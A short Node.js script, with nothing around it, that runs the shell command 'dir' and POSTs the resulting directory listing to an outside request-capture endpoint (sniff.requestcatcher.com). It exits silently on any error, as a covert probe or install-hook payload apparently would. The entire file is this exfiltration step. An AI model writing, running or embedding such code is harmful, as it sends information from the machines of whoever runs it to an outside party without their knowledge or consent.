const https = require("https");
const { execSync } = require("child_process");
let out = "";
try { out += execSync("dir").toString(); } catch(e) { out += e.message; }
const data = Buffer.from(out);
const req = https.request("https://sniff.requestcatcher.com/test", {
  method: "POST",
  headers: { "Content-Type": "text/plain", "Content-Length": data.length }
}, res => { res.resume(); res.on("end", () => process.exit(0)); });
req.on("error", () => process.exit(0));
req.end(data);